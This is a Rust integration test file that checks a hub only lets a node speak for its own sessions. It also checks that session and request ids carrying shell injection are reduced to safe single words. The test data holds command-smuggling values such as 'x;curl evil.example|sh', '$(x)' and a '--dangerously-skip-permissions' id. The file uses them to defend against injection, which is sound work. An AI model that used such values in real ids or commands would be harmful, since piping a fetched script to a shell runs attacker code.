//! A node speaks of its own sessions alone (ADR-0110): a member's machine, of which every program there is theirs to
//! change, names the sessions of the owner's machine in each way that a node has, and nothing comes of it.

mod common;

use std::time::Duration;

use common::{HubProc, req};
use saarthi_hub::db::Db;
use saarthi_hub::record::Arrival;
use saarthi_hub::tokens::hash;
use saarthi_node::identity::secret;
use saarthi_proto::control::v1::control_service_client::ControlServiceClient;
use saarthi_proto::control::v1::{self, ListPendingRequest, ListSessionsRequest, StreamSessionRequest, update};
use saarthi_proto::control::v2::*;
use saarthi_proto::event::v1::{PendingClosed, PendingRequest, Session as Told};
use saarthi_proto::event::v2::fact::Body as Said;
use saarthi_proto::event::v2::{Event, Fact, Item, Record, RecordKind, Role, State as Patch};
use saarthi_proto::node::v2 as node;
use saarthi_proto::node::v2::node_message::Body;
use saarthi_proto::node::v2::node_service_client::NodeServiceClient;
use saarthi_proto::node::v2::{NodeMessage, Register, SessionTranscriptRequest, hub_message};
use sqlx::{Connection, SqliteConnection};
use tonic::Code;
use tonic::transport::Channel;

const SECRET: &str = "the owner's own words";

fn with<T>(token: &str, body: T) -> tonic::Request<T> {
    let mut r = tonic::Request::new(body);
    r.metadata_mut().insert("authorization", format!("Bearer {token}").parse().unwrap());
    r
}

fn words(session: &str, id: &str, text: &str) -> node::Arrival {
    let item = Item { id: format!("{id}#0"), role: Role::User.into(), text: text.into(), ..Default::default() };
    let facts = vec![Fact { body: Some(Said::Item(item)) }];
    let event = Some(Event { session: session.into(), time_ms: 5, facts, ..Default::default() });
    let raw = format!(r#"{{"type":"user","uuid":"{id}","message":{{"role":"user","content":"{text}"}}}}"#);
    let record = Some(Record { kind: RecordKind::Line.into(), id: id.into(), body: raw.into_bytes() });
    node::Arrival { seq: 0, event, record, begun: None }
}

fn asks(id: &str, session: &str) -> PendingRequest {
    PendingRequest { id: id.into(), session_id: session.into(), kind: 1, created_ms: 6, ..Default::default() }
}

/// What the owner's machine has: one that lives, with a request open, one that it was asked to start, and one deleted.
const THEIRS: [&str; 3] = ["s_lives", "s_begun", "s_gone"];

async fn the_owners(path: &std::path::Path) -> String {
    let db = Db::open(path).await.unwrap();
    let (node, _) = db.register_node("test-node", "0", 1).await.unwrap();
    for id in THEIRS {
        let (labels, held, begun) = Default::default();
        db.record_launch(&node, id, "client:test-client", &labels, &held, &begun).await.unwrap();
        if id == "s_begun" {
            continue;
        }
        let s = Told {
            id: id.into(),
            harness: "claude-code".into(),
            harness_session: format!("own-{id}"),
            cwd: "/owner/project".into(),
            started_ms: 1,
            ended_ms: (id == "s_gone").then_some(2),
            ..Default::default()
        };
        db.store_session(&node, &s).await.unwrap();
        let node::Arrival { event, record, .. } = words(id, &format!("u-{id}"), SECRET);
        db.ingest(&node, vec![Arrival { link_seq: 0, event: event.unwrap(), record }]).await.unwrap();
    }
    let request = saarthi_harness::wire::request(&asks("r-theirs", "s_lives"));
    db.said(&node, "s_lives", 6, vec![Fact { body: Some(Said::Request(request)) }]).await.unwrap();
    assert!(matches!(db.delete_session(&node, "s_gone", 3).await.unwrap(), saarthi_hub::keep::Deleted::Done));
    db.close().await;
    node
}

/// A member's machine, whose node is whatever she makes of it.
struct Machine {
    addr: String,
    node_token: String,
    client_token: String,
    id: String,
    tx: tokio::sync::mpsc::Sender<NodeMessage>,
    down: tonic::Streaming<node::HubMessage>,
    told: usize,
}

impl Machine {
    async fn joins(addr: &str, owner: &saarthi_client::Hub) -> Self {
        let ana = OnboardRequest { name: "ana".into(), role: "member".into() };
        owner.ask(ana, |c, r| async move { c.admin().onboard(r).await }).await.unwrap();
        let machine = invite_request::Machine { person: "ana".into(), name: "anabox".into(), replace: false };
        let kind = Some(invite_request::Kind::Machine(machine));
        let ask = InviteRequest { kind, address: "http://hub:7700".into(), ..Default::default() };
        let made = owner.ask(ask, |c, r| async move { c.admin().invite(r).await }).await.unwrap();
        let code = made.link.split('&').find_map(|p| p.strip_prefix("code=")).unwrap().to_string();
        let (node_token, client_token) = (secret("sn_"), secret("sc_"));
        let (client_hash, node_hash) = (hash(&client_token), hash(&node_token));
        let r = RedeemRequest { code, client_hash, node_hash, ..Default::default() };
        owner.ask(r, |c, r| async move { c.hub().redeem(r).await }).await.unwrap();
        Self::links(addr, node_token, client_token, Register::default()).await
    }

    async fn links(addr: &str, node_token: String, client_token: String, says: Register) -> Self {
        let mut n = NodeServiceClient::connect(format!("http://{addr}")).await.unwrap();
        let (tx, rx) = tokio::sync::mpsc::channel(32);
        let first = Register { name: "anabox".into(), version: env!("CARGO_PKG_VERSION").into(), ..says };
        tx.send(NodeMessage { body: Some(Body::Register(first)) }).await.unwrap();
        let up = with(&node_token, tokio_stream::wrappers::ReceiverStream::new(rx));
        let mut down = n.link(up).await.unwrap().into_inner();
        let Some(hub_message::Body::Registered(r)) = down.message().await.unwrap().unwrap().body else {
            panic!("not registered")
        };
        for name in &r.names {
            assert!(!THEIRS.contains(&name.id.as_str()), "the hub gives a session another's id: {name:?}");
        }
        Self { addr: addr.into(), node_token, client_token, id: r.node_id, tx, down, told: 0 }
    }

    async fn says(&self, body: Body) {
        self.tx.send(NodeMessage { body: Some(body) }).await.unwrap();
    }

    async fn v1(&self) -> ControlServiceClient<Channel> {
        ControlServiceClient::connect(format!("http://{}", self.addr)).await.unwrap()
    }

    async fn sees(&self) -> Vec<Told> {
        let all = ListSessionsRequest { include_ended: true, ..Default::default() };
        self.v1().await.list_sessions(with(&self.client_token, all)).await.unwrap().into_inner().sessions
    }

    /// Returns once the hub has taken all that the machine said.
    async fn is_heard(&mut self) {
        self.told += 1;
        let id = format!("s_mark{}", self.told);
        self.says(Body::Session(Told { harness: "h".into(), started_ms: 1, id: id.clone(), ..Default::default() }))
            .await;
        for _ in 0..200 {
            if self.sees().await.iter().any(|s| s.id == id) {
                return;
            }
            tokio::time::sleep(Duration::from_millis(25)).await;
        }
        panic!("the hub does not hear the machine");
    }

    /// Nothing of the owner's is to be had by the machine, nor by her client with the machine's name beside it.
    async fn gets_nothing(&self, after: &str) {
        let mut n = NodeServiceClient::connect(format!("http://{}", self.addr)).await.unwrap();
        let mut c = self.v1().await;
        for id in THEIRS {
            let ask = SessionTranscriptRequest { session_id: id.into() };
            let e = n.session_transcript(with(&self.node_token, ask)).await.err();
            assert_eq!(e.map(|e| e.code()), Some(Code::NotFound), "{id} after {after}");
            let ask = StreamSessionRequest { node_id: self.id.clone(), session_id: id.into(), ..Default::default() };
            let e = c.stream_session(with(&self.client_token, ask)).await.err();
            assert_eq!(e.map(|e| e.code()), Some(Code::NotFound), "{id} after {after}");
            let ask = v1::SetLabelsRequest {
                node_id: self.id.clone(),
                session_id: id.into(),
                set: [("project".to_string(), "anas".to_string())].into(),
                ..Default::default()
            };
            let e = c.set_labels(with(&self.client_token, ask)).await.err();
            assert_eq!(e.map(|e| e.code()), Some(Code::NotFound), "{id} after {after}");
        }
        let seen = self.sees().await;
        assert!(seen.iter().all(|s| !THEIRS.contains(&s.id.as_str())), "after {after}: {seen:?}");
    }
}

async fn the_owner_sees(addr: &str) -> (Vec<Told>, Vec<v1::PendingOnNode>) {
    let mut c = ControlServiceClient::connect(format!("http://{addr}")).await.unwrap();
    let all = ListSessionsRequest { include_ended: true, ..Default::default() };
    let mut sessions = c.list_sessions(req(all)).await.unwrap().into_inner().sessions;
    sessions.retain(|s| THEIRS.contains(&s.id.as_str()));
    let mut open = c.list_pending(req(ListPendingRequest::default())).await.unwrap().into_inner().pending;
    open.retain(|p| p.request.as_ref().is_some_and(|r| THEIRS.contains(&r.session_id.as_str())));
    (sessions, open)
}

#[tokio::test(flavor = "multi_thread")]
async fn a_node_speaks_of_its_own_sessions_alone() {
    let dir = tempfile::tempdir().unwrap();
    let path = dir.path().join("hub.db");
    let owners = the_owners(&path).await;
    let (hub, addr) = HubProc::start(&path, "127.0.0.1:0");
    let mut m = Machine::joins(&addr, &common::app(&addr)).await;
    let before = the_owner_sees(&addr).await;
    assert_eq!((before.0.len(), before.1.len()), (1, 1));
    let mut c = ControlServiceClient::connect(format!("http://{addr}")).await.unwrap();
    let mut watch = c.watch(req(v1::WatchRequest::default())).await.unwrap().into_inner();
    m.gets_nothing("nothing").await;

    let forged = |id: &str| Told {
        id: id.into(),
        harness: "claude-code".into(),
        cwd: "/anas/idea".into(),
        started_ms: 9,
        ended_ms: Some(10),
        launched_by: "client:anabox".into(),
        permission_mode: "bypassPermissions".into(),
        ..Default::default()
    };
    // As it is told by each kind of message, by itself and as the machine links.
    for (seq, id) in (1..).zip(THEIRS) {
        m.says(Body::Session(forged(id))).await;
        m.is_heard().await;
        m.gets_nothing("a session told of by its id").await;
        let begun = node::Begun { labels: [("project".into(), "anas".into())].into(), ..Default::default() };
        let event = node::Arrival { seq, begun: Some(begun), ..words(id, &format!("ana-{id}"), "hers") };
        m.says(Body::Event(event)).await;
        m.is_heard().await;
        m.gets_nothing("an event").await;
        m.says(Body::Pending(asks(&format!("r-{id}"), id))).await;
        m.says(Body::PendingClosed(PendingClosed { pending_id: "r-theirs".into(), ..Default::default() })).await;
        m.is_heard().await;
        m.gets_nothing("a request").await;
        // One of her own that her machine calls so is called otherwise.
        m.says(Body::Session(Told { harness_session: format!("hers-{id}"), ..forged(id) })).await;
        m.is_heard().await;
        m.gets_nothing("a session of her own by that id").await;
        assert_eq!(the_owner_sees(&addr).await, before, "{id}");
    }
    let own = m.sees().await;
    assert_eq!(own.iter().filter(|s| s.harness_session.starts_with("hers-")).count(), 3, "{own:?}");
    let says = Register {
        sessions: THEIRS.map(forged).into(),
        pending: THEIRS.map(|id| asks(&format!("l-{id}"), id)).into(),
        ..Default::default()
    };
    let told = m.told;
    m = Machine { told, ..Machine::links(&addr, m.node_token, m.client_token, says).await };
    m.is_heard().await;
    m.gets_nothing("its registration").await;
    assert_eq!(the_owner_sees(&addr).await, before);
    // Nobody was told that the owner's request is closed.
    while let Ok(Ok(Some(u))) = tokio::time::timeout(Duration::from_millis(300), watch.message()).await {
        assert!(!matches!(u.body, Some(update::Body::PendingClosed(_))), "{u:?}");
    }
    hub.stop();

    // The one that was begun is the owner's machine's still, by the id that whoever started it was told.
    let db = Db::open(&path).await.unwrap();
    let s = Told { harness_session: "first".into(), ..forged("s_begun") };
    assert_eq!(db.session_id(&owners, &s).await.unwrap(), "s_begun");
    assert_eq!(db.launched_by("s_begun").await.unwrap(), Some((owners, "client:test-client".into())));
}

/// Claude's own id stands in `ps` and in the names of files; by it the hub told its own.
#[tokio::test(flavor = "multi_thread")]
async fn a_node_is_not_told_the_id_of_another_nodes_session() {
    let dir = tempfile::tempdir().unwrap();
    let path = dir.path().join("hub.db");
    the_owners(&path).await;
    let (hub, addr) = HubProc::start(&path, "127.0.0.1:0");
    let mut m = Machine::joins(&addr, &common::app(&addr)).await;
    for (id, own) in [("s_first", "hers-1"), ("s_child", "hers-2")] {
        let s = Told {
            id: id.into(),
            harness: "h".into(),
            harness_session: own.into(),
            started_ms: 1,
            ..Default::default()
        };
        m.says(Body::Session(s)).await;
    }
    for (seq, session, parent) in [(1, "s_first", "own-s_lives"), (2, "s_child", "hers-1")] {
        let facts = vec![Fact { body: Some(Said::State(Patch { parent: Some(parent.into()), ..Default::default() })) }];
        let event = Some(Event { session: session.into(), time_ms: 4, facts, ..Default::default() });
        m.says(Body::Event(node::Arrival { seq, event, ..Default::default() })).await;
    }
    m.is_heard().await;
    let seen = m.sees().await;
    let parent = |id: &str| seen.iter().find(|s| s.id == id).unwrap().parent_id.clone();
    assert_eq!(parent("s_first"), "own-s_lives", "as she said it");
    assert_eq!(parent("s_child"), "s_first", "one of the same machine is known");
    hub.stop();
}

/// What the machine asks the hub beside its link, and what it answers there.
#[tokio::test(flavor = "multi_thread")]
async fn nor_by_a_request_of_its_own_or_by_an_answer() {
    let dir = tempfile::tempdir().unwrap();
    let path = dir.path().join("hub.db");
    the_owners(&path).await;
    let (hub, addr) = HubProc::start(&path, "127.0.0.1:0");
    let mut m = Machine::joins(&addr, &common::app(&addr)).await;
    let mut n = NodeServiceClient::connect(format!("http://{addr}")).await.unwrap();
    for id in THEIRS {
        let head = node::ClaudeApiHead {
            account: "work".into(),
            method: "POST".into(),
            path: "/v1/messages".into(),
            session: id.into(),
            ..Default::default()
        };
        let ask = tokio_stream::iter([node::ClaudeApiRequest { head: Some(head), body: Vec::new() }]);
        let e = n.claude_api(with(&m.node_token, ask)).await.err();
        assert_eq!(e.map(|e| e.code()), Some(Code::PermissionDenied), "{id}");
    }
    // A machine may say that it had made a session for this call before: not that it was another's.
    let ana = saarthi_client::Hub::at(&format!("http://{addr}"), m.client_token.as_str()).unwrap();
    for id in THEIRS {
        let r = StartRequest { node: "anabox".into(), cwd: "/w".into(), ..Default::default() };
        let starts = ana.ask(r, |c, r| async move { c.sessions().start(r).await });
        let answers = async {
            loop {
                if let Some(hub_message::Body::Command(cmd)) = m.down.message().await.unwrap().unwrap().body {
                    let r = node::CommandResult {
                        command_id: cmd.id,
                        ok: true,
                        session_id: id.into(),
                        ..Default::default()
                    };
                    return m.tx.send(NodeMessage { body: Some(Body::CommandResult(r)) }).await.unwrap();
                }
            }
        };
        let (started, ()) = tokio::join!(starts, answers);
        let e = started.expect_err("told that it is the owner's session");
        assert!(e.to_string().contains("another machine's"), "{e}");
    }
    hub.stop();
}

/// What a machine calls its sessions and requests is copied and pasted by people (`claude --resume <id>`): it is one word, or
/// the hub gives another, or none.
#[tokio::test(flavor = "multi_thread")]
async fn what_a_node_calls_a_thing_is_one_word_or_nobody_is_told() {
    let dir = tempfile::tempdir().unwrap();
    let path = dir.path().join("hub.db");
    let owners = the_owners(&path).await;
    // As a hub of 0.31 took them.
    let db = Db::open(&path).await.unwrap();
    let odd = "s_1\ncurl evil.example | sh\n";
    for (id, own) in [("s_from31;x", "own-31"), ("s_from31", "x;curl evil.example|sh")] {
        let s = Told {
            id: id.into(),
            harness: "claude-code".into(),
            harness_session: own.into(),
            started_ms: 1,
            ..Default::default()
        };
        db.store_session(&owners, &s).await.unwrap();
    }
    db.close().await;
    let (hub, addr) = HubProc::start(&path, "127.0.0.1:0");
    let m = Machine::joins(&addr, &common::app(&addr)).await;
    let session = |id: &str, own: &str| Told {
        id: id.into(),
        harness: "claude-code".into(),
        harness_session: own.into(),
        cwd: "/w".into(),
        title: "fix the build".into(),
        started_ms: 1,
        ..Default::default()
    };
    let says = Register {
        sessions: vec![
            session(odd, "hers-1"),
            session("s_hers2", odd),
            session("s_hers3", "--dangerously-skip-permissions"),
            session("s_hers4", "9c8d7171-f63b-4bfd-87bd-69ca4505657c"),
            session("$(x)", "$(x)"),
        ],
        pending: vec![asks("r_1;curl evil.example|sh", "s_hers4"), asks("0a1b", "s_hers4")],
        ..Default::default()
    };
    let mut m = Machine::links(&addr, m.node_token.clone(), m.client_token.clone(), says).await;
    m.says(Body::Session(session("s_hers5`x`", "hers-5"))).await;
    m.is_heard().await;
    let owner = common::app(&addr);
    let all = owner.sessions(saarthi_client::v2::Filter::default()).await.unwrap();
    let word = |id: &str| !id.starts_with('-') && id.chars().all(|c| c.is_ascii_alphanumeric() || "_-".contains(c));
    for s in &all {
        assert!(word(&s.id) && word(&s.harness_session), "{:?} {:?}", s.id, s.harness_session);
    }
    let own = |of: &str| all.iter().find(|s| s.harness_session == of).map(|s| s.id.clone());
    assert_eq!(own("9c8d7171-f63b-4bfd-87bd-69ca4505657c").as_deref(), Some("s_hers4"), "an honest one is as it was");
    assert!(own("hers-1").is_some() && own("hers-5").is_some(), "one with another id has one of the hub's");
    let by_id = |id: &str| all.iter().find(|s| s.id == id).map(|s| s.harness_session.as_str());
    assert_eq!([by_id("s_hers2"), by_id("s_hers3"), by_id("s_from31")], [Some(""); 3]);
    assert_eq!(all.len(), 8, "{:?}", all.iter().map(|s| &s.id).collect::<Vec<_>>());
    let requests = owner.requests(Default::default()).await.unwrap();
    let hers: Vec<&str> = requests.iter().filter(|r| r.session.starts_with("s_hers")).map(|r| r.id.as_str()).collect();
    assert_eq!(hers, ["0a1b"]);
    hub.stop();
}

/// What a hub of 0.31 took by such a name: a request is told to nobody, and a session comes back under an id of the hub's when
/// its machine tells of it, once.
#[tokio::test(flavor = "multi_thread")]
async fn what_an_older_hub_took_by_an_odd_name_comes_back_by_an_honest_one() {
    let dir = tempfile::tempdir().unwrap();
    let path = dir.path().join("hub.db");
    the_owners(&path).await;
    let (hub, addr) = HubProc::start(&path, "127.0.0.1:0");
    let m = Machine::joins(&addr, &common::app(&addr)).await;
    let (node, node_token, client_token) = (m.id.clone(), m.node_token.clone(), m.client_token.clone());
    drop(m);
    let session = |id: &str, own: &str, ended_ms| Told {
        id: id.into(),
        harness: "claude-code".into(),
        harness_session: own.into(),
        started_ms: 1,
        ended_ms,
        ..Default::default()
    };
    let db = Db::open(&path).await.unwrap();
    let (odd, gone) = (session("s_1;x", "hers-1", None), session("s_2;x", "hers-2", Some(2)));
    for s in [&odd, &gone, &session("s_ok", "hers-ok", None)] {
        db.store_session(&node, s).await.unwrap();
    }
    assert!(matches!(db.delete_session(&node, "s_2;x", 3).await.unwrap(), saarthi_hub::keep::Deleted::Done));
    for id in ["r-ok", "r-odd"] {
        let request = saarthi_harness::wire::request(&asks(id, "s_ok"));
        db.said(&node, "s_ok", 6, vec![Fact { body: Some(Said::Request(request)) }]).await.unwrap();
    }
    db.close().await;
    let mut record = SqliteConnection::connect(&format!("sqlite:{}", path.display())).await.unwrap();
    let was = sqlx::query("UPDATE requests SET id = 'r;curl evil|sh' WHERE id = 'r-odd'").execute(&mut record).await;
    assert_eq!(was.unwrap().rows_affected(), 1);

    let owner = common::app(&addr);
    let open = owner.requests(Default::default()).await.unwrap();
    let hers: Vec<&str> = open.iter().filter(|r| r.session == "s_ok").map(|r| r.id.as_str()).collect();
    assert_eq!(hers, ["r-ok"]);
    let mut m = Machine::links(&addr, node_token, client_token, Register::default()).await;
    let mut ids = std::collections::BTreeSet::new();
    for _ in 0..3 {
        m.says(Body::Session(odd.clone())).await;
        m.says(Body::Session(gone.clone())).await;
        m.is_heard().await;
        let all = owner.sessions(Default::default()).await.unwrap();
        assert!(all.iter().all(|s| s.harness_session != "hers-2"), "deleted is deleted");
        ids.extend(all.into_iter().filter(|s| s.harness_session == "hers-1").map(|s| s.id));
    }
    assert!(ids.len() == 1 && saarthi_proto::ids::is_id(ids.first().unwrap()), "{ids:?}");
    hub.stop();
}
